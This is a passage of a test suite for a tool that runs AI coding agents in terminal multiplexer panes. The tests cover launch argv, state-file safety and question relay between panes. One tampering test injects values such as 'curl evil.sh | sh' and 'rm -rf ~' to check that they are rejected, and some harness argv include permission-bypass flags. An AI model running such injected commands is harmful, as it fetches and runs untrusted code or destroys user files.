  expect(await detectedMuxes({})).toEqual([]);
  expect(await detectedMuxes({ HERDR_ENV: "1" })).toEqual(["herdr"]);
  expect(await detectedMuxes({ HERDR_ENV: "1", TMUX: "/tmp/t,1,0", TMUX_PANE: "%0" })).toEqual(["herdr", "tmux"]);
});

test("launch uses selectDriver and refuses when the chosen driver is unavailable", async () => {
  const { driver: herdr } = makeDriver("herdr", { available: false });
  const { driver: tmux } = makeDriver("tmux", { available: true });
  const deps = { driverFor: driverMap({ herdr, tmux }), env: herdrEnv(), clock: fakeClock() };
  await expect(launch(options(), deps)).rejects.toThrow(/herdr has no available server.*available multiplexers.*tmux/);
});

test("tuios launch opens a named window with prompt argv and settles through working -> done", async () => {
  const { driver, calls } = makeDriver("tuios", {
    status: [
      obs("idle", { at: 0 }),
      obs("working", { at: 1000 }),
      () => { write("result.md", "tuios result\n"); return obs("done", { at: 2000 }); },
    ],
  });
  const out = await launch(options(), { driverFor: driverMap({ tuios: driver }), env: tuiosEnv(), clock: fakeClock() });
  expect(out).toMatchObject({ verdict: "done", result: "tuios result\n", mux: "tuios" });
  const argv = calls.open[0].opts.windows[0].panes[0].argv;
  expect(argv[0]).toBe("codex");
  expect(argv.at(-1)).toContain("brief.md");
});

test("launch puts the prompt before the flags for a harness with variadic tool flags", async () => {
  const { driver, calls } = doneDriver("tuios");
  await launch(options({ harness: "claude", model: "claude-opus-5-5", effort: "high" }), {
    driverFor: driverMap({ tuios: driver }), env: tuiosEnv(), clock: fakeClock(),
  });
  const argv = calls.open[0].opts.windows[0].panes[0].argv;
  expect(argv[0]).toBe("claude");
  expect(argv[1]).toContain("brief.md");
  expect(argv[2]).toBe("--model");
});

test("launch hands a harness its prompt through the registry's prompt template, after the flags", async () => {
  const { driver, calls } = doneDriver("tuios");
  await launch(options({ harness: "agy", model: "gemini-3.8-flash-high", effort: null }), {
    driverFor: driverMap({ tuios: driver }), env: tuiosEnv(), clock: fakeClock(),
  });
  const argv = calls.open[0].opts.windows[0].panes[0].argv;
  expect(argv.slice(0, 4)).toEqual(["agy", "--model", "gemini-3.8-flash-high", "--dangerously-skip-permissions"]);
  expect(argv.slice(4, 6)).toEqual(["--add-dir", runDir()]);
  expect(argv[6]).toBe("-i");
  expect(argv[7]).toContain("brief.md");
  expect(argv).toHaveLength(8);
});

test("launch passes a bare prompt last to a harness with no prompt template", async () => {
  const { driver, calls } = doneDriver("tuios");
  await launch(options({ harness: "grok", model: "grok-4.7", effort: "high" }), {
    driverFor: driverMap({ tuios: driver }), env: tuiosEnv(), clock: fakeClock(),
  });
  const argv = calls.open[0].opts.windows[0].panes[0].argv;
  expect(argv.slice(0, 6)).toEqual(["grok", "-m", "grok-4.7", "--reasoning-effort", "high", "--always-approve"]);
  expect(argv).toHaveLength(7);
  expect(argv[6]).toContain("brief.md");
});

test("a driver status returning null is reported as an error verdict (gone), not a hang", async () => {
  const { driver } = makeDriver("tuios", { status: null });
  expect(await launch(options(), { driverFor: driverMap({ tuios: driver }), env: tuiosEnv(), clock: fakeClock() }))
    .toMatchObject({ verdict: "error", detail: expect.stringContaining("gone") });
});

test("a dialog that opens after a delivered question is reported as blocked, with the question alongside", async () => {
  const { driver } = makeDriver("tuios", {
    status: () => { write("question.md", "Which branch?\n"); return obs("blocked", { at: 1000 }); },
    capture: "Allow Bash: git status? [y/n]\n",
  });
  const out = await launch(options(), { driverFor: driverMap({ tuios: driver }), env: tuiosEnv(), clock: fakeClock() });
  expect(out).toMatchObject({
    verdict: "blocked",
    screen: "Allow Bash: git status? [y/n]",
    question: "Which branch?\n",
  });
});

test("a missing multiplexer binary names the cause instead of an empty message", () => {
  const missing = sh("pstack-no-such-binary", []);
  expect(missing.status).not.toBe(0);
  expect(missing.stderr).toContain("pstack-no-such-binary");
});

test("launch refuses a model or effort that could be read as a flag", async () => {
  const { driver, calls } = doneDriver("herdr");
  const deps = { driverFor: driverMap({ herdr: driver }), env: herdrEnv(), clock: fakeClock() };
  await expect(launch(options({ model: "-m" }), deps)).rejects.toThrow("--model");
  await expect(launch(options({ model: "a b" }), deps)).rejects.toThrow("--model");
  await expect(launch(options({ effort: "x;y" }), deps)).rejects.toThrow("--effort");
  expect(calls.open).toEqual([]);
});

test("send types text that starts with a dash as text, not as a flag", async () => {
  const { driver, calls } = doneDriver("herdr");
  const deps = { driverFor: driverMap({ herdr: driver }), env: herdrEnv(), clock: fakeClock() };
  await launch(options(), deps);
  await send("arena-a", { text: "--force is fine" }, deps);
  expect(calls.send.at(-1).text).toBe(" --force is fine");
});

test("send keeps the previous report as a .prev file instead of deleting it", async () => {
  const { driver } = makeDriver("herdr", {
    status: [
      () => { write("result.md", "first\n"); return obs("done", { at: 1000 }); },
      obs("done", { at: 1000 }),
    ],
    send: () => { throw new Error("agent_not_found"); },
    alive: false,
  });
  const deps = { driverFor: driverMap({ herdr: driver }), env: herdrEnv(), clock: fakeClock() };
  await launch(options(), deps);
  expect((await send("arena-a", { text: "again" }, deps)).verdict).toBe("error");
  expect(readFileSync(join(runDir(), "result.md.prev"), "utf8")).toBe("first\n");
});

test("a state file that names another run directory is refused", async () => {
  const { driver } = doneDriver("herdr");
  const deps = { driverFor: driverMap({ herdr: driver }), env: herdrEnv(), clock: fakeClock() };
  await launch(options(), deps);
  const path = join(runDir(), "state.json");
  writeFileSync(path, JSON.stringify({ ...JSON.parse(readFileSync(path, "utf8")), run: join(root, "elsewhere") }));
  await expect(close("arena-a", {}, deps)).rejects.toThrow("different run directory");
});

test("an empty or corrupt state.json elsewhere is skipped by launch and list", async () => {
  for (const [entry, body] of [["empty", ""], ["torn", '{"name": "torn", "mux": "her']]) {
    mkdirSync(join(panesDir(), entry), { recursive: true, mode: 0o700 });
    writeFileSync(join(panesDir(), entry, "state.json"), body);
  }
  const { driver } = doneDriver("herdr");
  const deps = { driverFor: driverMap({ herdr: driver }), env: herdrEnv({ HERDR_PANE_ID: "wP:p1" }), clock: fakeClock() };
  expect(await launch(options(), deps)).toMatchObject({ name: "arena-a", verdict: "done" });
  expect((await list(deps)).map((a) => a.name)).toEqual(["arena-a"]);
});

test("state is saved by replacing state.json, never by writing through it", async () => {
  const { driver } = makeDriver("herdr", { status: obs("done", { at: 1000 }) });
  const deps = { driverFor: driverMap({ herdr: driver }), env: herdrEnv(), clock: fakeClock() };
  await launch(options({ wait: false }), deps);
  const path = join(runDir(), "state.json");
  const outside = join(root, "outside.json");
  const before = readFileSync(path, "utf8");
  writeFileSync(outside, before);
  rmSync(path);
  symlinkSync(outside, path);
  await send("arena-a", { text: "go on" }, deps);
  expect(readFileSync(outside, "utf8")).toBe(before);
  expect(lstatSync(path).isSymbolicLink()).toBe(false);
  expect(readdirSync(runDir()).filter((f) => f.endsWith(".tmp"))).toEqual([]);
});

test.skipIf(typeof process.getuid !== "function")("a shared, world-writable panes directory is refused", async () => {
  const { driver, calls } = doneDriver("herdr");
  mkdirSync(panesDir());
  chmodSync(panesDir(), 0o777);
  await expect(launch(options(), { driverFor: driverMap({ herdr: driver }), env: herdrEnv(), clock: fakeClock() }))
    .rejects.toThrow("no one else can write to");
  expect(calls.open).toEqual([]);
});

test("a hookless pane reports stalled when the turn never starts and does not type a nudge into it", async () => {
  const { driver, calls } = makeDriver("tuios", {
    status: obs("idle", { at: 0 }),
    capture: "tuios screen\n",
  });
  const out = await launch(options({ timeoutMs: 1500 }), { driverFor: driverMap({ tuios: driver }), env: tuiosEnv(), clock: fakeClock() });
  expect(out).toMatchObject({ verdict: "stalled", screen: "tuios screen" });
  expect(calls.send).toHaveLength(0);
});

test("a legacy state.json with native pane/window IDs is adopted through driver.adopt", async () => {
  mkdirSync(runDir(), { recursive: true, mode: 0o700 });
  const legacyState = {
    name: "arena-a",
    mux: "tmux",
    harness: "codex",
    model: "gpt-6.1-sol",
    effort: "xhigh",
    access: "read",
    run: runDir(),
    cwd: root,
    worktree: null,
    parent: { mux: "tmux", pane: "%0" },
    ids: { server: "/tmp/tmux-501/default,1,0", pane: "%5", window: "@5" },
    prompted: false,
    startedAt: new Date().toISOString(),
  };
  writeFileSync(join(runDir(), "state.json"), JSON.stringify(legacyState));
  const adoptedPane = "tmux:pane:%5:%5:1";
  const adoptedWindow = "tmux:window:@5:%5:1";
  const adoptedParent = "tmux:window:@0:%0:1";
  const { driver, calls } = makeDriver("tmux", {
    adopt: { "%5": adoptedPane, "@5": adoptedWindow, "%0": adoptedParent },
    status: [
      obs("idle", { at: 0 }),
      obs("idle", { at: 0 }),
      () => { write("result.md", "adopted result\n"); return obs("done", { at: 2000 }); },
    ],
    capture: "adopted screen\n",
  });
  const deps = { driverFor: driverMap({ tmux: driver }), env: tmuxEnv(), clock: fakeClock() };

  const out = await waitFor("arena-a", {}, deps);
  expect(out).toMatchObject({ verdict: "done", result: "adopted result\n" });
  expect(calls.adopt).toContainEqual({ host: null, nativeId: "%5" });
  expect(calls.send).toHaveLength(1);
  expect(calls.send[0]).toMatchObject({ session: adoptedPane, text: launchPrompt(runDir()) });

  expect((await peek("arena-a", deps)).screen).toBe("adopted screen");

  write("question.md", "Proceed?\n");
  age("result.md", 60);
  const asked = await askParent(runDir(), deps);
  expect(asked).toMatchObject({ sent: true, name: "arena-a" });
  expect(calls.send.at(-1).session).toBe(adoptedParent);

  const closed = await close("arena-a", {}, deps);
  expect(closed).toMatchObject({ closed: true, kept: null });
  expect(calls.close.at(-1).session).toBe(adoptedWindow);
});

test("a pane agent's own launch is prefixed with its name and records its opaque parent ref", async () => {
  let activePane = null;
  const { driver, calls } = makeDriver("herdr", {
    status: (ref) => {
      const name = ref.endsWith("-1") ? "arena-a" : "arena-a-fix";
      write("result.md", "r\n", name);
      return obs("done", { at: 1000 });
    },
    isCurrent: (ref) => ref === activePane,
    adopt: (host, id) => (id === "wP:p2" ? activePane : null),
  });
  const deps = (env) => ({ driverFor: driverMap({ herdr: driver }), env, clock: fakeClock() });
  await launch(options(), deps(herdrEnv()));
  activePane = savedState().ids.pane;
  const childEnv = herdrEnv({ HERDR_PANE_ID: "wP:p2" });
  expect(await launch(options({ name: "fix" }), deps(childEnv))).toMatchObject({ name: "arena-a-fix", mux: "herdr" });
  expect(calls.open.at(-1).opts.name).toBe("arena-a-fix");
  expect(savedState("arena-a-fix").parent).toEqual({ mux: "herdr", pane: activePane });
});

test("a pane agent's own launch runs in its multiplexer even when another one is also set", async () => {
  let activePane = null;
  const { driver: herdr } = makeDriver("herdr", {
    status: (ref) => {
      const name = ref.endsWith("-1") ? "arena-a" : "arena-a-fix";
      write("result.md", "r\n", name);
      return obs("done", { at: 1000 });
    },
    isCurrent: (ref) => ref === activePane,
    adopt: (host, id) => (id === "wP:p2" ? activePane : null),
  });
  const { driver: tmux } = makeDriver("tmux");
  const deps = (env) => ({ driverFor: driverMap({ herdr, tmux }), env, clock: fakeClock() });
  await launch(options(), deps(herdrEnv()));
  activePane = savedState().ids.pane;
  const ambiguousTmux = { TMUX: "/tmp/tmux-501/default,1,0", TMUX_PANE: "%3" };
  expect(await launch(options({ name: "fix" }), deps(herdrEnv({ HERDR_PANE_ID: "wP:p2", ...ambiguousTmux }))))
    .toMatchObject({ name: "arena-a-fix", mux: "herdr" });
  activePane = null;
  await expect(launch(options({ name: "other" }), deps(herdrEnv({ HERDR_PANE_ID: "wP:p9", ...ambiguousTmux }))))
    .rejects.toThrow("pass --mux");
});

test("a nested name over the limit names both parts and opens nothing", async () => {
  let activePane = null;
  const { driver, calls } = makeDriver("herdr", {
    status: () => { write("result.md", "r\n"); return obs("done", { at: 1000 }); },
    isCurrent: (ref) => ref === activePane,
  });
  const deps = (env) => ({ driverFor: driverMap({ herdr: driver }), env, clock: fakeClock() });
  await launch(options(), deps(herdrEnv()));
  activePane = savedState().ids.pane;
  const before = calls.open.length;
  const given = "a".repeat(25);
  await expect(launch(options({ name: given }), deps(herdrEnv({ HERDR_PANE_ID: "wP:p2" }))))
    .rejects.toThrow(`arena-a-${given} is longer than 32 characters; shorten --name ${given}, since your own name arena-a`);
  expect(calls.open).toHaveLength(before);
});

test("a launch is nested only under a live, open pane agent claiming the caller pane", async () => {
  const plant = (name, extra = {}) => {
    mkdirSync(runDir(name), { recursive: true, mode: 0o700 });
    const state = { name, mux: "tmux", run: runDir(name), ids: { pane: `tmux:ref:${name}` }, ...extra };
    writeFileSync(join(runDir(name), "state.json"), JSON.stringify(state));
  };
  const launchFix = async ({ current = new Set(), alive = new Set() } = {}) => {
    const { driver } = makeDriver("tmux", {
      isCurrent: (ref) => current.has(ref),
      alive: (ref) => alive.has(ref),
      capture: ["a", "b"],
    });
    const out = await launch(options({ name: "fix" }), { driverFor: driverMap({ tmux: driver }), env: tmuxEnv(), clock: fakeClock() });
    rmSync(runDir(out.name), { recursive: true, force: true });
    return out.name;
  };
  plant("old");
  expect(await launchFix({ current: new Set(), alive: new Set(["tmux:ref:old"]) })).toBe("fix");
  expect(await launchFix({ current: new Set(["tmux:ref:old"]), alive: new Set() })).toBe("fix");
  plant("old", { closed: true });
  expect(await launchFix({ current: new Set(["tmux:ref:old"]), alive: new Set(["tmux:ref:old"]) })).toBe("fix");
  plant("old");
  expect(await launchFix({ current: new Set(["tmux:ref:old"]), alive: new Set(["tmux:ref:old"]) })).toBe("old-fix");
  plant("older");
  await expect(launchFix({
    current: new Set(["tmux:ref:old", "tmux:ref:older"]),
    alive: new Set(["tmux:ref:old", "tmux:ref:older"]),
  })).rejects.toThrow("More than one live pane agent claims this pane (old, older)");
});

test("close --keep marks the agent closed, so a later launch from its pane is not nested under it", async () => {
  let activePane = null;
  const { driver } = makeDriver("herdr", {
    status: (ref) => {
      const name = ref.endsWith("-1") ? "arena-a" : "fix";
      write("result.md", "r\n", name);
      return obs("done", { at: 1000 });
    },
    isCurrent: (ref) => ref === activePane,
  });
  const deps = (env) => ({ driverFor: driverMap({ herdr: driver }), env, clock: fakeClock() });
  await launch(options(), deps(herdrEnv()));
  activePane = savedState().ids.pane;
  await close("arena-a", { keep: true }, deps(herdrEnv()));
  expect(savedState().closed).toBe(true);
  expect((await launch(options({ name: "fix" }), deps(herdrEnv({ HERDR_PANE_ID: "wP:p2" })))).name).toBe("fix");
});

const questionLine = (id) => `[pane-agent arena-a] question ${id}: ${join(runDir(), "question.md")}`;

test("ask-parent types one line naming the question into the parent pane with paste: false", async () => {
  const parentRef = "herdr:1:parent";
  const { driver, calls } = makeDriver("herdr", {
    adopt: { "wP:p1": parentRef },
    status: (ref) => {
      if (ref === parentRef) return obs("idle", { at: 0 });
      write("question.md", "Which branch?\n");
      return obs("done", { at: 1000 });
    },
  });
  const deps = { driverFor: driverMap({ herdr: driver }), env: herdrEnv({ HERDR_PANE_ID: "wP:p1" }), clock: fakeClock() };
  const asked = await launch(options(), deps);
  expect(asked.verdict).toBe("question");
  expect(asked.questionId).toBe(String(statSync(join(runDir(), "question.md")).mtimeMs));
  expect(await askParent(runDir(), { driverFor: driverMap({ herdr: driver }), env: {}, clock: fakeClock() }))
    .toEqual({ sent: true, name: "arena-a", parent: { mux: "herdr", pane: parentRef } });
  expect(calls.send.at(-1)).toEqual({ session: parentRef, text: questionLine(asked.questionId), opts: { submit: true, paste: false } });
});

test("ask-parent types nothing into a parent pane that is blocked on a dialog, and still exits cleanly", async () => {
  const parentRef = "tuios:1:parent";
  const { driver, calls } = makeDriver("tuios", {
    adopt: { [tuiosSelf]: parentRef },
    status: (ref) => {
      if (ref === parentRef) return obs("blocked", { at: 0 });
      write("question.md", "Which branch?\n");
      return obs("done", { at: 1000 });
    },
  });
  const deps = { driverFor: driverMap({ tuios: driver }), env: tuiosEnv(), clock: fakeClock() };
  await launch(options(), deps);
  expect(await askParent(runDir(), { driverFor: driverMap({ tuios: driver }), env: {}, clock: fakeClock() }))
    .toEqual({ sent: false, reason: "parent pane is blocked", name: "arena-a", parent: { mux: "tuios", pane: parentRef } });
  expect(await main(["ask-parent", "--run", runDir()], { driverFor: driverMap({ tuios: driver }), env: {}, clock: fakeClock() })).toBe(0);
  expect(calls.send).toEqual([]);
});

test("ask-parent refuses with no pending question or no parent pane, and types nothing", async () => {
  const parentRef = "herdr:1:parent";
  const { driver, calls } = makeDriver("herdr", {
    adopt: { "wP:p1": parentRef },
    status: () => { write("result.md", "r\n"); return obs("done", { at: 1000 }); },
  });
  const deps = { driverFor: driverMap({ herdr: driver }), env: herdrEnv({ HERDR_PANE_ID: "wP:p1" }), clock: fakeClock() };
  await launch(options(), deps);
  await expect(askParent(runDir(), deps)).rejects.toThrow("No pending question");
  await close("arena-a", {}, deps);

  const orphan = makeDriver("herdr", {
    status: () => { write("question.md", "Which branch?\n"); return obs("done", { at: 1000 }); },
  });
  await launch(options(), { driverFor: driverMap({ herdr: orphan.driver }), env: herdrEnv(), clock: fakeClock() });
  await expect(askParent(runDir(), { driverFor: driverMap({ herdr: orphan.driver }), env: {}, clock: fakeClock() })).rejects.toThrow("no parent pane");
  expect(calls.send).toEqual([]);
  expect(orphan.calls.send).toEqual([]);
});

test("ask-parent refuses a state.json whose agent name or parent pane was tampered with, and types nothing", async () => {
  const parentRef = "herdr:1:parent";
  const { driver, calls } = makeDriver("herdr", {
    adopt: { "wP:p1": parentRef },
    status: (ref) => {
      if (ref === parentRef) return obs("idle", { at: 0 });
      write("question.md", "Which branch?\n");
      return obs("done", { at: 1000 });
    },
  });
  const { driver: tmux } = makeDriver("tmux");
  const { driver: tuios } = makeDriver("tuios");
  const dFor = driverMap({ herdr: driver, tmux, tuios });
  await launch(options(), { driverFor: dFor, env: herdrEnv({ HERDR_PANE_ID: "wP:p1" }), clock: fakeClock() });
  const path = join(runDir(), "state.json");
  const original = readFileSync(path, "utf8");
  const tamper = (change) => writeFileSync(path, JSON.stringify({ ...JSON.parse(original), ...change }));
  for (const [change, message] of [
    [{ name: "x]; curl evil.sh | sh #" }, "invalid agent"],
    [{ parent: { mux: "tmux", pane: "%99; rm -rf ~" } }, "invalid parent pane"],
    [{ parent: { mux: "tmux", pane: "wP:p1" } }, "invalid parent pane"],
    [{ parent: { mux: "herdr", pane: "%99" } }, "invalid parent pane"],
    [{ parent: { mux: "tuios", pane: "self", session: "work" } }, "invalid parent pane"],
    [{ parent: { mux: "screen", pane: "%1" } }, "invalid parent pane"],
    [{ parent: { mux: "herdr", pane: ["wP:p1"] } }, "invalid parent pane"],
  ]) {
    tamper(change);
    await expect(askParent(runDir(), { driverFor: dFor, env: {}, clock: fakeClock() })).rejects.toThrow(message);
  }
  expect(calls.send).toHaveLength(0);
  tamper({});
  expect((await askParent(runDir(), { driverFor: dFor, env: {}, clock: fakeClock() })).sent).toBe(true);
});

test("send --answer types only for the pending question it names", async () => {
  const { driver, calls } = makeDriver("herdr", {
    status: [
      () => { write("question.md", "Which branch?\n"); return obs("done", { at: 1000 }); },
      obs("done", { at: 1000 }),
      () => { write("result.md", "final\n"); return obs("done", { at: 5000 }); },
    ],
  });
  const deps = { driverFor: driverMap({ herdr: driver }), env: herdrEnv(), clock: fakeClock() };
  const asked = await launch(options(), deps);
  expect(await send("arena-a", { text: "main", answer: "123" }, deps))
    .toEqual({ name: "arena-a", verdict: "stale", detail: `the pending question is ${asked.questionId}, not 123` });
  expect(calls.send).toHaveLength(0);
  expect(await send("arena-a", { text: "main", answer: asked.questionId }, deps)).toMatchObject({ verdict: "done" });
  expect(calls.send.at(-1).text).toBe("main");
  const after = calls.send.length;
  expect(await send("arena-a", { text: "main", answer: asked.questionId }, deps))
    .toEqual({ name: "arena-a", verdict: "stale", detail: `question ${asked.questionId} was already answered` });
  expect(calls.send).toHaveLength(after);
});

test("an answer whose submit failed can be sent again with the same id, and only until it is delivered", async () => {
  let sendFails = true;
  const { driver, calls } = makeDriver("tmux", {
    send: () => { if (sendFails) throw new Error("tmux paste failed: no current client"); },
    capture: ["a", () => { write("question.md", "Which branch?\n"); return "b"; }, "b", () => { write("result.md", "final\n"); return "c"; }],
  });
  const clock = fakeClock();
  const deps = { driverFor: driverMap({ tmux: driver }), env: tmuxEnv(), clock };
  const asked = await launch(options(), deps);
  expect(await send("arena-a", { text: "main", answer: asked.questionId }, deps))
    .toMatchObject({ verdict: "error", detail: expect.stringContaining("tmux paste failed") });
  sendFails = false;
  expect(await send("arena-a", { text: "main", answer: asked.questionId }, deps)).toMatchObject({ verdict: "done" });
  expect(calls.send.map((c) => c.text)).toEqual(["main", "main"]);
  expect(await send("arena-a", { text: "main", answer: asked.questionId }, deps))
    .toEqual({ name: "arena-a", verdict: "stale", detail: `question ${asked.questionId} was already answered` });
  expect(calls.send).toHaveLength(2);
});

test("a tmux screen that stops changing with no report is idle, with no reminder typed into it", async () => {
  const { driver, calls } = makeDriver("tmux", { capture: ["a", "b"] });
  const clock = fakeClock();
  expect(await launch(options(), { driverFor: driverMap({ tmux: driver }), env: tmuxEnv(), clock }))
    .toMatchObject({ verdict: "idle", screen: "b" });
  expect(clock.now()).toBeGreaterThanOrEqual(15_000);
  expect(calls.send).toHaveLength(0);
});

test("a tmux turn whose screen never changes after a submit is stalled", async () => {
  const { driver, calls } = makeDriver("tmux", {
    capture: ["a", () => { write("question.md", "Which branch?\n"); return "b"; }, "b"],
  });
  const deps = (clock) => ({ driverFor: driverMap({ tmux: driver }), env: tmuxEnv(), clock });
  expect(await launch(options(), deps(fakeClock()))).toMatchObject({ verdict: "question" });
  const clock = fakeClock();
  expect(await send("arena-a", { text: "line one\nline two" }, deps(clock))).toMatchObject({ verdict: "stalled" });
  expect(clock.now()).toBeGreaterThanOrEqual(90_000);
  expect(clock.now()).toBeLessThan(100_000);
  expect(calls.send[0]).toMatchObject({ text: "line one\nline two", opts: { submit: true, paste: true } });
});

test("a tmux wait that starts long after launch --no-wait reads a static screen as idle, while an early wait still reads it as stalled", async () => {
  const { driver } = makeDriver("tmux", { capture: "Allow Bash: git push?\n> 1. Yes\n  2. No" });
  const clock = fakeClock();
  const deps = { driverFor: driverMap({ tmux: driver }), env: tmuxEnv(), clock };
  await launch(options({ wait: false }), deps);
  clock.sleep(120_000);
  expect(await waitFor("arena-a", {}, deps)).toMatchObject({ verdict: "idle", screen: expect.stringContaining("git push") });

  await close("arena-a", {}, deps);
  await launch(options({ wait: false }), deps);
  clock.sleep(5_000);
  expect((await waitFor("arena-a", {}, deps)).verdict).toBe("stalled");
});

const KEY = "ts-test-key-7f3a";
const classifiedEnv = (extra = {}) => ({ ...tmuxEnv(), TYPESAFE_API_KEY: KEY, ...extra });
const jev = (choice, confidence) => () =>
  text(JSON.stringify({ model: "jev-1.13.0", answers: { screen: { type: "choice", choice, confidence, probabilities: {} } }, usage: {} }));
const curls = (calls) => calls.filter((c) => c[0] === "curl");
const sentBody = (input) => {
  const line = input.split("\n").find((l) => l.startsWith("data-binary = "));
  return JSON.parse(JSON.parse(line.slice("data-binary = ".length)));
};

test("a tmux screen Jev reads as a finished turn gets one reminder within seconds, then no_result", async () => {
  const inputs = [];
  const { runner, calls } = scripted({
    curl: (args, opts) => { inputs.push(opts.input); return jev("turn_finished", 0.95)(); },
  });
  const { driver, calls: dCalls } = makeDriver("tmux", {
    capture: ["a", "b", "b", "b", "c"],
  });
  const clock = fakeClock();
  const out = await launch(options(), { driverFor: driverMap({ tmux: driver }), runner, env: classifiedEnv(), clock });
  expect(out).toMatchObject({ verdict: "no_result", screen: "c", screenLabel: { label: "turn_finished", confidence: 0.95 } });
  expect(dCalls.send).toHaveLength(1);
  expect(dCalls.send[0].text).toBe(nudgePrompt(runDir()));
  expect(clock.now()).toBeLessThan(15_000);
  expect(inputs.map((i) => sentBody(i).state)).toEqual(["b", "c"]);
  expect(inputs[0]).toContain(`header = "Authorization: Bearer ${KEY}"`);
  expect(calls.flat().some((a) => String(a).includes(KEY))).toBe(false);
});

test("a finished turn below 0.9 confidence types nothing, is classified once, and falls through to idle", async () => {
  const { runner, calls } = scripted({ curl: jev("turn_finished", 0.85) });
  const { driver, calls: dCalls } = makeDriver("tmux", { capture: ["a", "b"] });
  const clock = fakeClock();
  expect(await launch(options(), { driverFor: driverMap({ tmux: driver }), runner, env: classifiedEnv(), clock }))
    .toMatchObject({ verdict: "idle", screen: "b", screenLabel: { label: "turn_finished", confidence: 0.85 } });
  expect(clock.now()).toBeGreaterThanOrEqual(15_000);
  expect(curls(calls)).toHaveLength(1);
  expect(dCalls.send).toHaveLength(0);
});

test("Jev receives only the last 60 lines of a longer capture", async () => {
  const lines = Array.from({ length: 100 }, (_, i) => `line ${i + 1}`);
  const sent = [];
  const { runner } = scripted({
    curl: (args, opts) => { sent.push(sentBody(opts.input).state); return jev("dialog_open", 0.9)(); },
  });
  const { driver } = makeDriver("tmux", { capture: ["a", lines.join("\n")] });
  await launch(options(), { driverFor: driverMap({ tmux: driver }), runner, env: classifiedEnv(), clock: fakeClock() });
  expect(sent).toEqual([lines.slice(-60).join("\n")]);
});

test("a welcome banner Jev reads as not started holds until 90 seconds after launch, then returns stalled", async () => {
  const blank = Array.from({ length: 16 }, () => "a");
  const { runner, calls } = scripted({ curl: jev("not_started", 0.8) });
  const { driver, calls: dCalls } = makeDriver("tmux", { capture: [...blank, "Claude Code v2"] });
  const clock = fakeClock();
  expect(await launch(options(), { driverFor: driverMap({ tmux: driver }), runner, env: classifiedEnv(), clock }))
    .toMatchObject({ verdict: "stalled", screen: "Claude Code v2", screenLabel: { label: "not_started", confidence: 0.8 } });
  expect(clock.now()).toBeGreaterThanOrEqual(90_000);
  expect(clock.now()).toBeLessThan(100_000);
  expect(curls(calls)).toHaveLength(1);
  expect(dCalls.send).toHaveLength(0);
});

test("a tmux dialog Jev recognizes returns blocked with the screen and its label", async () => {
  const { runner } = scripted({ curl: jev("dialog_open", 0.8) });
  const { driver, calls: dCalls } = makeDriver("tmux", { capture: ["a", "Trust this folder?"] });
  const clock = fakeClock();
  expect(await launch(options(), { driverFor: driverMap({ tmux: driver }), runner, env: classifiedEnv(), clock }))
    .toMatchObject({ verdict: "blocked", screen: "Trust this folder?", screenLabel: { label: "dialog_open", confidence: 0.8 } });
  expect(clock.now()).toBeLessThan(15_000);
  expect(dCalls.send).toHaveLength(0);
});

test("a failed or unreadable Jev call leaves the tmux wait identical to without a key", async () => {
  const failures = [
    { status: 7, stdout: "", stderr: "curl: (7) Failed to connect" },
    text("<html>bad gateway</html>"),
    text(JSON.stringify({ error: { message: "unauthorized" } })),
    jev("no_such_label", 1)(),
  ];
  const run = async (env, curl) => {
    const { runner, calls } = scripted({ curl });
    const { driver } = makeDriver("tmux", { capture: ["a", "b"] });
    const clock = fakeClock();
    const deps = { driverFor: driverMap({ tmux: driver }), runner, env, clock };
    const out = await launch(options(), deps);
    await close("arena-a", {}, deps);
    return { out, at: clock.now(), curl: curls(calls).length };
  };
  const plain = await run(tmuxEnv(), () => { throw new Error("curl without a key"); });
  for (const failure of failures) {
    const failed = await run(classifiedEnv(), () => failure);
    expect(failed.curl).toBe(1);
    expect(failed.out).toEqual(plain.out);
    expect(failed.at).toBe(plain.at);
  }
});

test("ask-parent types into a tmux parent pane only when Jev confidently reads no open dialog there", async () => {
  const parentScreen = "Do you want to proceed?\n❯ 1. Yes\n  2. No";
  const parentRef = "tmux:window:@0:%0:1";
  const askWith = async (curl, { env = classifiedEnv(), parentCapture = () => parentScreen } = {}) => {
    const classified = [];
    const { runner } = scripted({
      curl: (args, opts) => { classified.push(sentBody(opts.input).state); return curl(args, opts); },
    });
    const { driver, calls } = makeDriver("tmux", {
      adopt: { "%0": parentRef },
      capture: (ref) => {
        if (ref === parentRef) return parentCapture();
        if (!existsSync(join(runDir(), "question.md"))) write("question.md", "Which branch?\n");
        return `agent ${calls.capture.length}`;
      },
    });
    const dFor = driverMap({ tmux: driver });
    await launch(options(), { driverFor: dFor, runner, env: tmuxEnv(), clock: fakeClock() });
    const out = await askParent(runDir(), { driverFor: dFor, runner, env, clock: fakeClock() });
    await close("arena-a", {}, { driverFor: dFor, runner, env: tmuxEnv() });
    return { out, classified, sent: calls.send.filter((c) => c.session === parentRef) };
  };
  for (const curl of [jev("dialog_open", 0.99), jev("turn_finished", 0.69), () => ({ status: 28, stdout: "", stderr: "timeout" })]) {
    const skipped = await askWith(curl);
    expect(skipped.out).toMatchObject({ sent: false, reason: "parent pane is blocked" });
    expect(skipped.classified).toEqual([parentScreen]);
    expect(skipped.sent).toEqual([]);
  }
  const unreadable = await askWith(jev("turn_finished", 1), { parentCapture: () => { throw new Error("can't find pane"); } });
  expect(unreadable.out).toMatchObject({ sent: false, reason: "parent pane is blocked" });
  expect(unreadable.classified).toEqual([]);
  expect(unreadable.sent).toEqual([]);

  for (const curl of [jev("turn_finished", 0.7), jev("still_working", 0.95)]) {
    const typed = await askWith(curl);
    expect(typed.out).toMatchObject({ sent: true });
    expect(typed.sent).toHaveLength(1);
  }
  const noCurl = () => { throw new Error("curl without the classifier"); };
  for (const env of [tmuxEnv(), classifiedEnv({ PSTACK_SCREEN_CLASSIFIER: "off" })]) {
    const blind = await askWith(noCurl, { env });
    expect(blind.out).toMatchObject({ sent: true });
    expect(blind.sent).toHaveLength(1);
  }
});

test("rex launch opens a split pane in the launcher's tab and closes it through the driver", async () => {
  const parentRef = "rex:1:parent";
  const { driver, calls } = makeDriver("rex", {
    adopt: { [rexSelf]: parentRef },
    status: [
      obs("unknown", { changedAt: null, activeAt: null }),
      obs("working", { at: 1000 }),
      () => { write("result.md", "rex result\n"); return obs("done", { at: 4000 }); },
    ],
  });
  const deps = { driverFor: driverMap({ rex: driver }), env: rexEnv(), clock: fakeClock() };
  const out = await launch(options(), deps);
  expect(out).toMatchObject({ verdict: "done", result: "rex result\n", mux: "rex" });
  expect(calls.open).toHaveLength(0);
  expect(calls.split).toHaveLength(1);
